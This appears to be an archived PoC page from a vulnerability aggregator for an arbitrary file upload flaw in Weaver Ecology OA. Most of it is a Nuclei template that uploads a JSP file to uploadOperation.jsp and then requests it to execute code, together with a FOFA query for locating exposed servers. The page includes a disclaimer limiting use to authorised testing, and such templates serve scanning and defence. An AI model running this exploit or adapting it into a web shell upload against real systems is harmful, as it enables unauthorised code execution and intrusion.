---
title: 'ecology-arbitrary-file-upload: Ecology - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ecology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/57IF_tiPVBosMzmHSmJeI3gAjhvFYW_-OWc1pZfOyRkqvj4U6nPSU6vGKR_PBqIEgB4m12kZOWy0QeraUoKHjPUXsI5nk9zw
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-arbitrary-file-upload.yaml
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://s4e.io/tools/ecology-exportimport-uploadoperation-jsp-arbitrary-file-upload-scanner
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/ecology-uploadFiles-temp-upload.yaml
- https://www.weaver.com.cn/cs/securityDownload_en.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/weaver-ecology-ktreeuploadaction-file-upload.yaml
- https://app.opencve.io/cve/?vendor=weaver
---

# ecology-arbitrary-file-upload: Ecology - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/57IF_tiPVBosMzmHSmJeI3gAjhvFYW_-OWc1pZfOyRkqvj4U6nPSU6vGKR_PBqIEgB4m12kZOWy0QeraUoKHjPUXsI5nk9zw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ecology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology contains an arbitrary file upload vulnerability. An attacker can upload arbitrary files to the server, which in turn can be used to make the application execute file content as code, As a result, an attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: ecology-arbitrary-file-upload

info:
  name: Ecology - Arbitrary File Upload
  author: ritikchaddha
  severity: critical
  description: Ecology contains an arbitrary file upload vulnerability. An attacker can upload arbitrary files to the server, which in turn can be used to make the application execute file content as code, As a result, an attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-434
  metadata:
    max-request: 2
    fofa-query: app="泛微-协同办公OA"
  tags: ecology,fileupload,intrusive,vuln

http:
  - raw:
      - |
        POST /page/exportImport/uploadOperation.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFy3iNVBftjP6IOwo

        ------WebKitFormBoundaryFy3iNVBftjP6IOwo
        Content-Disposition: form-data; name="file"; filename="{{randstr}}.jsp"
        Content-Type: application/octet-stream

        <%out.print(364536*876356);new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
        ------WebKitFormBoundaryFy3iNVBftjP6IOwo--
      - |
        GET /page/exportImport/fileTransfer/{{randstr}}.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "status_code_1 == 200"
          - "contains(body_2, '319463310816') || status_code_2 == 200"
        condition: and
# digest: 4a0a00473045022068b48dbb5649f726d5b8b7502abfb32035549ce2f8feea651c96695d5e09522f022100cec939bc315e9fef7e6b3fc92ab4f233d2cffa61966fcad4815a2c7280ab4e86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-arbitrary-file-upload-ecology-arbitrary-file-upload.yaml`](../../pocs/2025/2025_ecology-arbitrary-file-upload-ecology-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-arbitrary-file-upload.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-arbitrary-file-upload.yaml
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://s4e.io/tools/ecology-exportimport-uploadoperation-jsp-arbitrary-file-upload-scanner
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/ecology-uploadFiles-temp-upload.yaml
- https://www.weaver.com.cn/cs/securityDownload_en.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/weaver-ecology-ktreeuploadaction-file-upload.yaml
- https://app.opencve.io/cve/?vendor=weaver
